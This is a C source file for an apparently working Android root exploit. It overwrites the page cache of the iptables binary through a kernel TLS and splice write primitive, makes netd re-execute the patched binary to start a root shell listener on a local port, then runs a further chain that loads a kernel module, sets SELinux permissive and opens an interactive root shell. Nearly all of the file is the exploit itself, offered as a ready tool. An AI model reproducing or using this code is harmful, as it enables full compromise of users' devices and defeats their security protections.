
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <linux/tls.h>
#include <sys/wait.h>
#include <arpa/inet.h>

#ifndef SOL_TLS
#define SOL_TLS 282
#endif
#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif

#define DEADMAN_PORT 45678
#define DW_STAGE_DIR "/data/local/tmp/dwroot"
#define SNAP_META_PATH DW_STAGE_DIR "/iptables.meta"
#define SNAP_DATA_PATH DW_STAGE_DIR "/iptables.orig"
#define SNAP_MAGIC 0x4457534eU /* "DWSN" */
#define SNAP_VERSION 1U

struct snap_meta {
    uint32_t magic;
    uint32_t version;
    char     path[128];
    uint64_t off;
    uint64_t len;
};

/* Runtime-resolved target (dynamic per device): default /system/bin/iptables.
 * ELF entry offset is parsed from the target's ELF header at runtime; there is
 * no device-specific offset fallback. */
static char   g_target_path[128] = "/system/bin/iptables";
static unsigned long g_target_off = 0;

static int write_file(const char *path, const unsigned char *data, size_t len, mode_t mode);
extern const unsigned char g_payload_start[], g_payload_end[];

static int elf_entry_offset(const char *path, unsigned long *out_off) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    unsigned char hdr[64];
    if (pread(fd, hdr, sizeof(hdr), 0) != (ssize_t)sizeof(hdr)) { close(fd); return -1; }
    if (hdr[0] != 0x7f || hdr[1] != 'E' || hdr[2] != 'L' || hdr[3] != 'F' ||
        hdr[4] != 2 || hdr[5] != 1) { close(fd); return -1; } /* ELF64 little-endian */
    uint16_t e_machine;
    memcpy(&e_machine, hdr + 18, 2);
    if (e_machine != 183) { close(fd); return -1; } /* EM_AARCH64 */
    uint64_t e_entry, e_phoff;
    uint16_t e_phentsize, e_phnum;
    memcpy(&e_entry, hdr + 24, 8);
    memcpy(&e_phoff, hdr + 32, 8);
    memcpy(&e_phentsize, hdr + 54, 2);
    memcpy(&e_phnum, hdr + 56, 2);
    unsigned char ph[56];
    for (int i = 0; i < e_phnum; i++) {
        if (pread(fd, ph, sizeof(ph), (off_t)(e_phoff + (uint64_t)i * e_phentsize)) != (ssize_t)sizeof(ph)) break;
        uint32_t p_type, p_flags;
        memcpy(&p_type, ph, 4);
        memcpy(&p_flags, ph + 4, 4);
        if (p_type != 1 || !(p_flags & 1)) continue; /* PT_LOAD, PF_X */
        uint64_t p_offset, p_vaddr, p_filesz;
        memcpy(&p_offset, ph + 8, 8);
        memcpy(&p_vaddr, ph + 16, 8);
        memcpy(&p_filesz, ph + 32, 8);
        if (e_entry >= p_vaddr && e_entry < p_vaddr + p_filesz) {
            *out_off = (unsigned long)(p_offset + (e_entry - p_vaddr));
            close(fd);
            return 0;
        }
    }
    close(fd);
    return -1;
}

static int resolve_target(void) {
    static const char *cands[] = { "/system/bin/iptables", "/system/bin/ip6tables", "/system/bin/iptables-restore" };
    for (size_t i = 0; i < sizeof(cands)/sizeof(cands[0]); i++) {
        unsigned long off = 0;
        if (elf_entry_offset(cands[i], &off) == 0) {
            snprintf(g_target_path, sizeof(g_target_path), "%s", cands[i]);
            g_target_off = off;
            fprintf(stderr, "[*] target resolved: %s entry file offset %#lx\n", g_target_path, g_target_off);
            return 0;
        }
    }
    fprintf(stderr, "[-] cannot parse ELF entry for known iptables targets\n");
    return -1;
}

static size_t payload_len(void) {
    return (size_t)(g_payload_end - g_payload_start);
}

static int pread_target(const char *path, unsigned long off, unsigned char *buf, size_t len) {
    if (len == 0 || len > 4096) return -1;
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = pread(fd, buf, len, (off_t)off);
    close(fd);
    return n == (ssize_t)len ? 0 : -1;
}

static int load_snapshot(struct snap_meta *m, unsigned char *buf, size_t bufsz) {
    int fd = open(SNAP_META_PATH, O_RDONLY);
    if (fd < 0) return -1;
    struct snap_meta tmp;
    ssize_t n = read(fd, &tmp, sizeof(tmp));
    close(fd);
    if (n != (ssize_t)sizeof(tmp) || tmp.magic != SNAP_MAGIC ||
        tmp.version != SNAP_VERSION) return -1;
    if (tmp.len == 0 || tmp.len > bufsz || tmp.len > 4096) return -1;
    if (memchr(tmp.path, '\0', sizeof(tmp.path)) == NULL || tmp.path[0] != '/') return -1;
    int dfd = open(SNAP_DATA_PATH, O_RDONLY);
    if (dfd < 0) return -1;
    n = read(dfd, buf, (size_t)tmp.len);
    close(dfd);
    if (n != (ssize_t)tmp.len) return -1;
    *m = tmp;
    return 0;
}

static int save_snapshot(const char *path, unsigned long off,
                         const unsigned char *data, size_t len) {
    if (len == 0 || len > 4096) return -1;
    mkdir(DW_STAGE_DIR, 0777);
    struct snap_meta m;
    memset(&m, 0, sizeof(m));
    m.magic = SNAP_MAGIC;
    m.version = SNAP_VERSION;
    if (snprintf(m.path, sizeof(m.path), "%s", path) >= (int)sizeof(m.path)) return -1;
    m.off = off;
    m.len = len;
    if (write_file(SNAP_DATA_PATH, data, len, 0600) != 0) return -1;
    if (write_file(SNAP_META_PATH, (const unsigned char *)&m, sizeof(m), 0600) != 0) return -1;
    return 0;
}

static int dw_write_pagecache(const char *path, off_t off, const unsigned char *payload, size_t plen) {
    int target = open(path, O_RDONLY);
    if (target < 0) { perror("open target"); return 1; }
    unsigned char before[4096], after[4096];
    if (plen > sizeof(before)) { fprintf(stderr, "payload too big\n"); close(target); return 1; }
    if (pread(target, before, plen, off) != (ssize_t)plen) { perror("pread before"); close(target); return 1; }
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { perror("socket"); close(target); return 1; }
    struct sockaddr_in a; memset(&a, 0, sizeof(a)); a.sin_family = AF_INET; a.sin_addr.s_addr = htonl(INADDR_LOOPBACK); a.sin_port = 0;
    if (bind(s, (struct sockaddr *)&a, sizeof(a)) < 0) { perror("bind"); close(s); close(target); return 1; }
    socklen_t alen = sizeof(a); getsockname(s, (struct sockaddr *)&a, &alen);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { perror("connect"); close(s); close(target); return 1; }
    int one = 1; setsockopt(s, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    if (setsockopt(s, IPPROTO_TCP, TCP_ULP, "tls", 4) < 0) { perror("TCP_ULP"); close(s); close(target); return 1; }
    struct tls12_crypto_info_aes_gcm_128 ci; memset(&ci, 0, sizeof(ci));
    ci.info.version = TLS_1_2_VERSION; ci.info.cipher_type = TLS_CIPHER_AES_GCM_128;
    if (setsockopt(s, SOL_TLS, TLS_TX, &ci, sizeof(ci)) < 0) { perror("TLS_TX"); close(s); close(target); return 1; }
    int p[2]; if (pipe(p) < 0) { perror("pipe"); close(s); close(target); return 1; }
    int sp[2]; if (socketpair(AF_UNIX, SOCK_STREAM, 0, sp) < 0) { perror("socketpair"); close(s); close(target); return 1; }
    char filler[16]; memset(filler, 'C', sizeof(filler));
    if (lseek(target, off, SEEK_SET) < 0) { perror("lseek"); return 1; }
    if (syscall(SYS_splice, target, NULL, p[1], NULL, plen, 0) != (ssize_t)plen) { perror("splice target->pipe"); return 1; }
    if (syscall(SYS_splice, p[0], NULL, s, NULL, plen, SPLICE_F_MORE) != (ssize_t)plen) { perror("splice pipe->tls"); return 1; }
    if (send(sp[0], filler, 16, 0) != 16) { perror("send filler"); return 1; }
    if (syscall(SYS_splice, sp[1], NULL, p[1], NULL, 16, 0) != 16) { perror("splice filler->pipe"); return 1; }
    if (syscall(SYS_splice, p[0], NULL, s, NULL, 16, SPLICE_F_MORE) != 16) { perror("splice pipe->tls filler"); return 1; }
    ssize_t n = send(s, payload, plen, MSG_MORE);
    if (n != (ssize_t)plen) { perror("send payload"); return 1; }
    (void)send(s, "Z", 1, 0);
    if (pread(target, after, plen, off) != (ssize_t)plen) { perror("pread after"); return 1; }
    size_t changed = 0; for (size_t i = 0; i < plen; i++) if (before[i] != after[i]) changed++;
    fprintf(stderr, "payload=%zu changed=%zu\n", plen, changed);
    close(p[0]); close(p[1]); close(sp[0]); close(sp[1]); close(s); close(target);
    return changed ? 0 : 10;
}

static int connect_45678(int timeout_ms) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct timeval tv; tv.tv_sec = timeout_ms / 1000; tv.tv_usec = (timeout_ms % 1000) * 1000;
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    struct sockaddr_in a; memset(&a, 0, sizeof(a)); a.sin_family = AF_INET; a.sin_port = htons(DEADMAN_PORT); a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (connect(s, (struct sockaddr *)&a, sizeof(a)) < 0) { close(s); return -1; }
    return s;
}

static void trigger_once(int round) {
    /* netd only re-forks iptables-restore when the current child exits; toggling wifi
       (connectivity -> netd -> iptables commands) reliably makes the child fail/exit
       on this device, then netd respawns it from the page cache we just overwrote. */
    switch (round % 4) {
        case 0: system("svc wifi disable >/dev/null 2>&1"); break;
        case 1: system("svc wifi enable >/dev/null 2>&1"); break;
        case 2: system("cmd connectivity airplane-mode disable >/dev/null 2>&1"); break;
        default: system("cmd connectivity airplane-mode enable >/dev/null 2>&1"); break;
    }
}

static int listener_up(void) {
    int s = connect_45678(200);
    if (s >= 0) { close(s); return 1; }
    return 0;
}

static int cmd_setup(void) {
    if (resolve_target() != 0) {
        fprintf(stderr, "[-] no supported iptables target with a parsable ELF entry; refusing to write at an unknown offset\n");
        return 1;
    }
    const size_t plen = payload_len();
    unsigned char cur[4096];
    if (plen == 0 || plen > sizeof(cur) ||
        pread_target(g_target_path, g_target_off, cur, plen) != 0) {
        fprintf(stderr, "[-] cannot read %s @ %#lx\n", g_target_path, g_target_off);
        return 1;
    }

    struct snap_meta meta;
    unsigned char snap[4096];
    int have_snap = (load_snapshot(&meta, snap, sizeof(snap)) == 0);
    if (have_snap &&
        (strcmp(meta.path, g_target_path) != 0 ||
         meta.off != (uint64_t)g_target_off || meta.len != (uint64_t)plen)) {
        fprintf(stderr, "[-] stale restore snapshot for %s @ %#llx (len %llu) does not match %s @ %#lx; reboot or remove %s\n",
                meta.path, (unsigned long long)meta.off, (unsigned long long)meta.len,
                g_target_path, g_target_off, SNAP_META_PATH);
        return 1;
    }

    if (memcmp(cur, g_payload_start, plen) == 0) {
        if (!have_snap) {
            fprintf(stderr, "[-] %s already contains the payload but no restore snapshot exists; reboot to reset page cache\n", g_target_path);
            return 1;
        }
        fprintf(stderr, "[*] target already patched; reusing restore snapshot\n");
    } else {
        if (!have_snap) {
            if (save_snapshot(g_target_path, g_target_off, cur, plen) != 0) {
                fprintf(stderr, "[-] cannot save restore snapshot to %s\n", SNAP_DATA_PATH);
                return 1;
            }
            fprintf(stderr, "[*] saved original bytes (%zu) to %s\n", plen, SNAP_DATA_PATH);
        } else if (memcmp(cur, snap, plen) != 0) {
            fprintf(stderr, "[-] target bytes match neither payload nor saved snapshot; reboot to reset page cache or remove %s\n", SNAP_DATA_PATH);
            return 1;
        }
        fprintf(stderr, "[*] writing embedded payload (%zu bytes) to %s @ %#lx\n", plen, g_target_path, g_target_off);
        if (dw_write_pagecache(g_target_path, g_target_off, g_payload_start, plen) != 0) {
            fprintf(stderr, "[-] dw_write failed\n"); return 1;
        }
    }
    fprintf(stderr, "[*] triggering netd to re-exec iptables-restore...\n");
    for (int i = 0; i < 16; i++) {
        trigger_once(i);
        usleep(700 * 1000);
        if (listener_up()) { fprintf(stderr, "[+] netd root shell is up on 127.0.0.1:%d\n", DEADMAN_PORT); return 0; }
    }
    fprintf(stderr, "[-] listener did not come up (try again)\n"); return 1;
}

static int cmd_shell(int argc, char **argv) {
    int s = connect_45678(1500);
    if (s < 0) { fprintf(stderr, "[-] cannot connect to 127.0.0.1:%d (run setup first?)\n", DEADMAN_PORT); return 1; }
    if (argc > 2) {
        /* one-shot command: join remaining args with spaces */
        char line[4096]; size_t off = 0;
        for (int i = 2; i < argc && off < sizeof(line) - 2; i++) { off += snprintf(line + off, sizeof(line) - off, "%s%s", i > 2 ? " " : "", argv[i]); }
        line[off++] = '\n'; line[off] = 0;
        if (send(s, line, off, 0) < 0) { perror("send"); close(s); return 1; }
        shutdown(s, SHUT_WR);
        /* read all */
        char b[4096]; ssize_t n; int got = 0;
        while ((n = recv(s, b, sizeof(b), 0)) > 0) { got = 1; fwrite(b, 1, n, stdout); }
        if (!got) fprintf(stderr, "[-] no output\n");
        close(s); return 0;
    }
    /* interactive: relay stdin->socket and socket->stdout */
    int in = 0, out = 1;
    fd_set rfds; int maxfd = s > in ? s : in;
    char b[4096];
    for (;;) {
        FD_ZERO(&rfds); FD_SET(in, &rfds); FD_SET(s, &rfds);
        int r = select(maxfd + 1, &rfds, NULL, NULL, NULL);
        if (r <= 0) continue;
        if (FD_ISSET(in, &rfds)) {
            ssize_t n = read(in, b, sizeof(b)); if (n <= 0) { shutdown(s, SHUT_WR); break; }
            if (send(s, b, n, 0) < 0) break;
        }
        if (FD_ISSET(s, &rfds)) {
            ssize_t n = recv(s, b, sizeof(b), 0); if (n <= 0) break;
            fwrite(b, 1, n, stdout); fflush(stdout);
        }
    }
    /* drain */
    ssize_t n; while ((n = recv(s, b, sizeof(b), 0)) > 0) fwrite(b, 1, n, stdout);
    close(s); return 0;
}

static int cmd_restore(void) {
    struct snap_meta meta;
    unsigned char snap[4096];
    if (load_snapshot(&meta, snap, sizeof(snap)) != 0) {
        fprintf(stderr, "[-] no valid restore snapshot at %s; reboot to reset the page cache\n", SNAP_META_PATH);
        return 1;
    }
    const size_t plen = payload_len();
    if (meta.len != (uint64_t)plen) {
        fprintf(stderr, "[-] restore snapshot length %llu does not match payload length %zu\n",
                (unsigned long long)meta.len, plen);
        return 1;
    }
    unsigned char cur[4096];
    if (pread_target(meta.path, (unsigned long)meta.off, cur, plen) != 0) {
        fprintf(stderr, "[-] cannot read %s @ %#llx\n", meta.path, (unsigned long long)meta.off);
        return 1;
    }
    if (memcmp(cur, snap, plen) == 0) {
        fprintf(stderr, "[+] %s already matches saved original bytes; nothing to restore\n", meta.path);
        return 0;
    }
    if (memcmp(cur, g_payload_start, plen) != 0) {
        fprintf(stderr, "[-] %s @ %#llx does not contain the expected payload; refusing to overwrite (snapshot %s)\n",
                meta.path, (unsigned long long)meta.off, SNAP_DATA_PATH);
        return 1;
    }
    /* 1) use the netd root shell to kill the payload's parent+child (both named
          iptables-restore). killall is available in toybox on this device. */
    int s = connect_45678(1500);
    if (s >= 0) {
        const char *cmd = "killall -9 iptables-restore 2>/dev/null; echo killdone\n";
        send(s, cmd, strlen(cmd), 0);
        shutdown(s, SHUT_WR);
        char b[512]; ssize_t n;
        while ((n = recv(s, b, sizeof(b), 0)) > 0) {}
        close(s);
        usleep(800 * 1000);
    } else {
        fprintf(stderr, "[-] listener not reachable (nothing to kill via shell)\n");
    }
    /* 2) write the saved original bytes back to the page cache */
    fprintf(stderr, "[*] restoring saved original bytes (%llu) to %s @ %#llx\n",
            (unsigned long long)meta.len, meta.path, (unsigned long long)meta.off);
    if (dw_write_pagecache(meta.path, (off_t)meta.off, snap, (size_t)meta.len) != 0) {
        fprintf(stderr, "[-] restore failed\n"); return 1;
    }
    unsigned char after[4096];
    if (pread_target(meta.path, (unsigned long)meta.off, after, plen) == 0 &&
        memcmp(after, snap, plen) == 0) {
        fprintf(stderr, "[+] restore verified for %s\n", meta.path);
    } else {
        fprintf(stderr, "[!] restore write completed but verification failed for %s\n", meta.path);
    }
    /* 3) nudge connectivity so netd respawns a fresh (original) iptables-restore */
    system("svc wifi disable >/dev/null 2>&1");
    usleep(500 * 1000);
    system("svc wifi enable >/dev/null 2>&1");
    return 0;
}


/* ---- stage-1 embedded blobs (DWRoot chain) ---- */
asm(
    ".section .rodata\n"
    ".global g_payload_start\n.global g_payload_end\n"
    "g_payload_start:\n.incbin \"blobs/netd_payload.bin\"\n"
    "g_payload_end:\n"
    ".global g_bootstrap_start\n.global g_bootstrap_end\n"
    "g_bootstrap_start:\n.incbin \"blobs/bootstrap\"\n"
    "g_bootstrap_end:\n"
    ".global g_ksud_start\n.global g_ksud_end\n"
    "g_ksud_start:\n.incbin \"blobs/ksud\"\n"
    "g_ksud_end:\n"
);
extern const unsigned char g_bootstrap_start[], g_bootstrap_end[];
extern const unsigned char g_ksud_start[], g_ksud_end[];

static int write_file(const char *path, const unsigned char *data, size_t len, mode_t mode) {
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) { fprintf(stderr, "[-] open %s: %s\n", path, strerror(errno)); return -1; }
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(fd, data + off, len - off);
        if (n <= 0) { fprintf(stderr, "[-] write %s: %s\n", path, strerror(errno)); close(fd); return -1; }
        off += (size_t)n;
    }
    close(fd);
    chmod(path, mode);
    return 0;
}

static int stage1_prepare(void) {
    mkdir(DW_STAGE_DIR, 0777);
    char path[256];
    snprintf(path, sizeof(path), "%s/bootstrap", DW_STAGE_DIR);
    if (write_file(path, g_bootstrap_start, (size_t)(g_bootstrap_end - g_bootstrap_start), 0755) != 0) return -1;
    snprintf(path, sizeof(path), "%s/ksud", DW_STAGE_DIR);
    if (write_file(path, g_ksud_start, (size_t)(g_ksud_end - g_ksud_start), 0755) != 0) return -1;
    snprintf(path, sizeof(path), "%s/dwroot.conf", DW_STAGE_DIR);
    char conf[256];
    char kmi[32] = "";
    {
        struct utsname u;
        if (uname(&u) == 0) {
            const char *m = strstr(u.release, "android");
            if (m) {
                int andr = atoi(m + 7);
                int maj = 0, min = 0;
                if (sscanf(u.release, "%d.%d", &maj, &min) == 2 && andr > 0)
                    snprintf(kmi, sizeof(kmi), "android%d-%d.%d", andr, maj, min);
            }
        }
    }
    snprintf(conf, sizeof(conf),
        "su_manager=com.sukisu.nova\n"
        "kmi=%s\n"
        "allow_shell=1\n"
        "soft_reboot=0\n"
        "disable_modules=0\n", kmi);
    if (kmi[0])
        fprintf(stderr, "[*] detected KMI: %s\n", kmi);
    else
        fprintf(stderr, "[!] cannot detect KMI from uname; leaving it empty (ksud will auto-detect)\n");
    if (write_file(path, (const unsigned char *)conf, strlen(conf), 0666) != 0) return -1;
    fprintf(stderr, "[+] stage files written to %s (bootstrap=%zu ksud=%zu)\n",
            DW_STAGE_DIR, (size_t)(g_bootstrap_end - g_bootstrap_start),
            (size_t)(g_ksud_end - g_ksud_start));
    return 0;
}

extern int exp_dw_main(int argc, char **argv);

static int cmd_full(int argc, char **argv) {
    (void)argc; (void)argv;
    /* stage 0: netd domain root shell via DirtyWrap -> iptables -> netd re-exec */
    if (cmd_setup() != 0) { fprintf(stderr, "[-] stage 0 (netd shell) failed\n"); return 1; }
    /* stage 1: DWRoot chain in shell domain (uid 2000): crash_dump bridge -> libc++ hook
       -> init tid=1 -> vendor_modprobe insmod dfroot.ko -> SELinux permissive */
    if (stage1_prepare() != 0) { fprintf(stderr, "[-] stage1 file preparation failed\n"); return 1; }
    fprintf(stderr, "[*] running stage 1 (DWRoot chain)...\n");
    char a0[] = "dwroot", a1[] = DW_STAGE_DIR;
    char *av[3] = { a0, a1, NULL };
    int rc = exp_dw_main(2, av);
    if (rc != 0) { fprintf(stderr, "[-] stage 1 returned %d\n", rc); return 1; }
    fprintf(stderr, "[+] stage 1 done. SELinux should be permissive now.\n");
    /* Now the netd-domain root shell (45678) is a full root shell (uid 0, permissive).
       Connect and hand the terminal over: send exec sh -i so a '#' prompt appears,
       then relay stdin/stdout until the user exits (Ctrl-D / exit). */
    int s = connect_45678(3000);
    if (s < 0) {
        fprintf(stderr, "[-] cannot connect to 127.0.0.1:%d\n", DEADMAN_PORT);
        fprintf(stderr, "[*] verify via: %s shell \"getenforce; id\"\n", argv[0]);
        return 0;
    }
    fprintf(stderr, "[+] dropping into root shell (uid=0, groups=0(root), u:r:su:s0, permissive). Type 'exit' to leave.\n");
    fprintf(stderr, "[!] note: the su domain only works while SELinux is permissive; do NOT run 'setenforce 1' inside this shell (it kills the shell). Reboot to restore Enforcing.\n");
    /* Try to switch the root shell's SELinux domain from netd to the standard root
       domain 'su' (works because SELinux is permissive now: writing /proc/self/attr/exec
       and exec'ing a real binary applies the requested context). */
    const char *boot =
        "echo -n u:r:su:s0 > /proc/self/attr/exec 2>/dev/null; "
        "exec /system/bin/sh -i\n";
    send(s, boot, strlen(boot), 0);
    usleep(200 * 1000);
    /* drain any banner/prompt already produced */
    {
        char b0[4096];
        ssize_t n0;
        fcntl(s, F_SETFL, fcntl(s, F_GETFL, 0) | O_NONBLOCK);
        while ((n0 = recv(s, b0, sizeof(b0), 0)) > 0) fwrite(b0, 1, n0, stdout);
        fcntl(s, F_SETFL, fcntl(s, F_GETFL, 0) & ~O_NONBLOCK);
    }
    fflush(stdout);
    int in = 0;
    fd_set rfds; int maxfd = s > in ? s : in;
    char b[4096];
    for (;;) {
        FD_ZERO(&rfds); FD_SET(in, &rfds); FD_SET(s, &rfds);
        int r = select(maxfd + 1, &rfds, NULL, NULL, NULL);
        if (r <= 0) continue;
        if (FD_ISSET(in, &rfds)) {
            ssize_t n = read(in, b, sizeof(b));
            if (n <= 0) { shutdown(s, SHUT_WR); break; }
            if (send(s, b, n, 0) < 0) break;
        }
        if (FD_ISSET(s, &rfds)) {
            ssize_t n = recv(s, b, sizeof(b), 0);
            if (n <= 0) break;
            fwrite(b, 1, n, stdout); fflush(stdout);
        }
    }
    ssize_t n; while ((n = recv(s, b, sizeof(b), 0)) > 0) fwrite(b, 1, n, stdout);
    close(s);
    return 0;
}

int main(int argc, char **argv) {
    if (argc < 2) { fprintf(stderr, "usage: %s setup | shell [cmd...] | restore\n", argv[0]); return 2; }
    if (!strcmp(argv[1], "setup")) return cmd_setup();
    if (!strcmp(argv[1], "shell")) return cmd_shell(argc, argv);
    if (!strcmp(argv[1], "restore")) return cmd_restore();
    if (!strcmp(argv[1], "full")) return cmd_full(argc, argv);
    fprintf(stderr, "unknown subcommand\n"); return 2;
}
